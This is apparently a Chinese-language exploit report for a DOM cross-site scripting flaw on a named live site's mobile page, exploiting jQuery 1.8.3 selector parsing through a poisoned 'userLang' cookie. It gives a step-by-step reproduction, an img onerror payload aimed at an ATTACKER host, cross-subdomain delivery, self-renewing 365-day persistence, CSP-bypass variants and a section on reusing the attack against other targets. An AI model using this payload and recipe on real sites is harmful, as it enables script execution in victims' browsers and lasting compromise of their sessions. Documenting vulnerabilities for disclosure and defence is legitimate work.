## 目标形态

页面：`https://www.eudemons.com/mobile/?lan=cn`
sink：`/mobile/resou../js/public.js?20261016` 第 288 行

```js
$('*[data-txt="' + pageLang + '"]').show()
```

`pageLang` 来自 cookie `userLang`：`checkCookie()` 读到 `cookieLang` 且 `url.length != 39` 时直接赋给 `pageLang`，随后 `switchTxt` 进入上述选择器。
页面加载 jQuery 1.8.3，无 CSP。

## 前置条件

1. 受害浏览器访问该 mobile 页，页面加载 public.js 并执行 `meo.fn.init`；
2. 攻击者能让受害浏览器在 `.父域` 写入 `userLang` cookie —— 任一 `*.父域` 子域能执行 JS 即可（同任务已确认 images / events / server 子域存在任意 JS 执行面），或直接接管子域；
3. 站点无 CSP（本目标确认无）。有 CSP 时内联 onerror 会被拦，需换 svg onload 并视 CSP 源白名单而定。

## 最小复现（CDP / headless Chromium）

```
# 0) 确认版本与 sink
Runtime.evaluate  jQuery.fn.jquery            -> "1.8.3"
# 1) 在任一 *.eudemons.com 上下文写 cookie（本步也可在 www 同源页执行）
document.cookie='userLang='+encodeURIComponent('<img src="https://ATTACKER/p" onerror="window.__zzX=1">')+'; Domain=.eudemons.com; Path=/; expires=Wed, 01 Jan 2027 00:00:00 GMT'
# 2) 导航到 sink 页
Page.navigate https://www.eudemons.com/mobile/?lan=cn
# 3) 读回标记
Runtime.evaluate window.__zzX             -> 1
# 4) Network 面板应出现
GET https://ATTACKER/p   (type=Image)
```

## 投递：跨子域 cookie 投毒（实测）

在任一兄弟子域（本例 images 子域）的文档上下文执行步骤 1，随后让用户访问 www mobile 页即触发。
实测：写入后访问 www → `window` 标记=9，且向验证者域 `/sib` 发起请求。

## 持久化：站点自写 365 天 cookie（实测）

`checkCookie` 用 `cookieParams{ expires:365 }` 把 `userLang` 回写到 `www.eudemons.com`（host-only）。
实测：删掉 `.eudemons.com` 的投毒副本、只保留站点自写的 www cookie，再次访问仍触发（marker=3）。
=> 一次投毒在受害者浏览器内自持久，且每次访问都会续期；无需持续投递。

## 判据（三条任一组合即可定成立）

- `window` 标记可读（用 `addScriptToEvaluateOnNewDocument` 埋 setter，导航后 `Runtime.evaluate` 读回）；
- Network 出现指向验证者域的请求（`type=Image`）；
- 控制台栈顶出现 `at HTMLImageElement.onerror (.../mobile/?lan=cn:570:21)`；
- 附带：`public.js:288` 抛 `TypeError: Cannot read properties of undefined (reading 'requiredetails') at Object.switchTxt` —— 说明已进入 switchTxt 且 payload 被当成索引，**不要求页面渲染出内容**。

## 本目标实测回显（2026-11-11，CDP 127.0.0.1:9443 直连）

```
payload = '<img src="https://zzmarker28193.invalid/p" onerror="window.__zzX=1">'   # Domain=.eudemons.com
marker_val      = 1
reqs_marker     = [{"url":"https://zzmarker28193.invalid/p","method":"GET","type":"Image"}]
marker_stack    = "at HTMLImageElement.onerror (https://www.eudemons.com/mobile/?lan=cn&v=x:570:21)"
console         = "Uncaught TypeError: Cannot read properties of undefined (reading 'requiredetails') at switchTxt (public.js?20261016:288:55)"
```
制品：`/opt/artex/data/tasks/13/i28193/probe2_result.json`、`probe4..9_result.json`（关键证据 `probe6_result.json`）。

## 失败时的常见原因

- jQuery 版本不对：>=1.9 quickExpr 收紧、>=3.5 htmlPrefilter 修复 → 不成立。先 `Runtime.evaluate jQuery.fn.jquery`。
- payload 形态不对：必须命中「非 #/< 前缀 + `<tag…>` + 任意尾巴」；以 `#` 开头或含干扰字符会走选择器分支。
- 只做选择器闭合（如 `cn"],*[data-txt="en`）：仅 show/hide 视觉注入，且随后 `mLangArr[v]` 取 undefined 抛 TypeError，可能中断后续 sink；要 JS 执行必须走 HTML 混淆分支。
- 有 CSP 或 onerror 被拦：改用 `<svg onload=...>`（parseHTML 建节点时 onload 同样触发），并核对 CSP 是否允许内联。
- 投递端漏写 `Domain=.父域`：www 收不到该 cookie。
- 页面没走 sink：非 mobile 路径、被地区/UA 跳转、public.js 未加载。
- 跨域请求被浏览器的 mixed-content / 私有网络策略挡：验证者域用 https。

## 通用化

换目标只需：确认 jQuery 1.8.x + 定位把可控值拼进选择器的调用点 + 确认值来源（cookie/参数/hash/postMessage）。payload 与判据不变。
